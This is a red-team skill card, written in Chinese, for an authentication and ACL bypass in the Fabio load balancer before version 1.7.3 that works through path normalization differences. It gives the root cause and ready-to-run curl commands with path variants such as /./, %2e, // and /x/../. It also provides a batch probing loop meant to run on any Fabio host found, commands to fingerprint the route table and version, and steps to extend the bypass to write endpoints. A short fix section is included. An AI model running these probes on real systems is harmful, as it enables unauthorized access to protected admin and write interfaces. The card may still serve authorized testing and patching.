---
name: fabio-path-acl-bypass
aliases: ["Fabio的auth路由绕过", "fabio路径变体绕acl", "负载均衡auth被绕过"]
description: "Use when 目标是 Fabio 负载均衡 <1.7.3：allow=/auth= 路由被 /./、//、%2e、/x/.. 路径变体绕过。"
version: 1.0.0
revision_date: 2026-11-24
license: MIT
category: redteam
tags: [fabio, load-balancer, gateway, path-normalization, acl-bypass, auth-bypass, cve, abraxas, go, 越权, cve-2026-104099]
---

# Fabio < 1.7.3 — 路径归一化差异绕过路由 ACL（cve-2026-104099，abraxas）

CVSS 3.1 **9.1** `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N`，CWE-41/289/863。GHSA-4hrh-34w3-5ww8。影响 **< 1.7.3**（实验室在 1.7.2 复现；**GHSA 元数据只写 <=1.6.5，1.7.0–1.7.2 被漏掉，按元数据筛资产会漏**）。

## 一、机理（一行看死）

```go
// route/table.go
if target = t.lookup(h, req.URL.Path, pick, match); target != nil {
```

`req.URL.Path` 是**原始未归一化**路径，`allow=` / `auth=` 是选中 target 的属性（`proxy/http_proxy.go` 里 `t.AccessDeniedHTTP(r)` → 403、`t.Authorized(...)` → 401）。同一个原始路径又原样转给后端。于是：**决定鉴权的是 Fabio 不认的那个路径，后端认的是归一化后的路径**。

典型条件是存在一条 catch-all `/` 路由指向同一个后端（静态路由常见配置，Consul 场景也常见 fallback）。

## 二、变异清单（全部实测 200 + witness）

```bash
T=http://fabio:9999
curl -s -o /dev/null -w '%{http_code}\n' "$T/admin/"          # 403 基线（allow=ip:192.0.2.1 永不匹配）
curl -s -o /dev/null -w '%{http_code}\n' "$T/./admin/"       # 200
curl -s -o /dev/null -w '%{http_code}\n' "$T/%2e/admin/"     # 200
curl -s -o /dev/null -w '%{http_code}\n' "$T//admin/"        # 200
curl -s -o /dev/null -w '%{http_code}\n' "$T/x/../admin/"    # 200
```

用 witness 判真假：lab 里保护页返回 `FABIO104099-WITNESS`，基线 403 无 witness，变体 200 带 witness。
1.7.3 上 `//admin/` 也回 200，但 body 是公开页、无 witness —— `url.Parse` 把 `//admin/` 当 scheme-relative URL，path 变成 `/`，落到开放路由，**不是绕过**，别误报。

## 三、批量探测（撞到 Fabio 就跑）

```bash
for p in '/admin/' '/./admin/' '/%2e/admin/' '//admin/' '/x/../admin/' '/admin/./' '/admin/%2e/' '/%2fadmin/' '/..%2fadmin/' '/%252e/admin/'; do
  code=$(curl -s -o /tmp/b -w '%{http_code}' --path-as-is "http://T:9999$p")
  echo "$code $p $(head -c 60 /tmp/b | tr -d '\n')"
done
```

`--path-as-is` 是关键（curl 默认会把 `./`、`..` 吃掉）。同类思路可套到 nginx/Envoy/Traefik 的 normalize 差异（见 `nginx-misconfig`、`gateway-partition-authz-sweep`）。

## 四、指纹

- 默认监听 **9999**（代理）/ **9998**（UI/admin），响应头可能带 `fabio` 字样，UI `/routes` 页可列路由。
- `curl -s http://T:9998/routes | head` 能列路由表（若 UI 开着）→ 直接看哪条挂了 `allow=`/`auth=`，找同后端的 fallback。
- 版本：`strings fabio | grep -i '^1\.'`、release 页比对；1.7.3 之后修。

## 五、判据

- **L1**：`/admin/` 403，`/./admin/` 200 且 body 不同 → 命中。
- **L2**：witness/敏感字段出现在变体响应里。
- **L3**：把变体换成写接口（POST/PUT）在 `auth=` 路由上复现 → 鉴权后操作。

gRPC 路由是另一个洞：`proto=grpc` 的 target **从不调用** `AccessDeniedHTTP`/`Authorized`，`allow=`/`auth=` 在 gRPC 路由上静默失效 —— 见 advisory 备注，可顺手验证。

## 六、坑

- curl 必须 `--path-as-is`，否则本地就归一化了，测不出来。
- 有的反代在前面先归一化，变体到不了 Fabio；从内网直连 9999 再试。
- catch-all 不存在时全变体 404（lab 负例），说明没有 fallback 路由 → 这条链不成立。
- 1.7.3 的 `//admin/` 200 是解析怪癖，不是洞；报之前先看 body。

## 七、修

升 1.7.3；或在 lookup 前 `path.Clean` + 解 `%2e` 后匹配（修复本意）。临时：上游反代拒绝 dot-segment/encoded-dot/双斜杠，并在后端自身做鉴权。

## 八、相关卡

`gateway-partition-authz-sweep`（网关多服务 authz 扫）、`nginx-misconfig`（alias/try_files 穿越）、`401-403-bypass`（路径变体矩阵）。
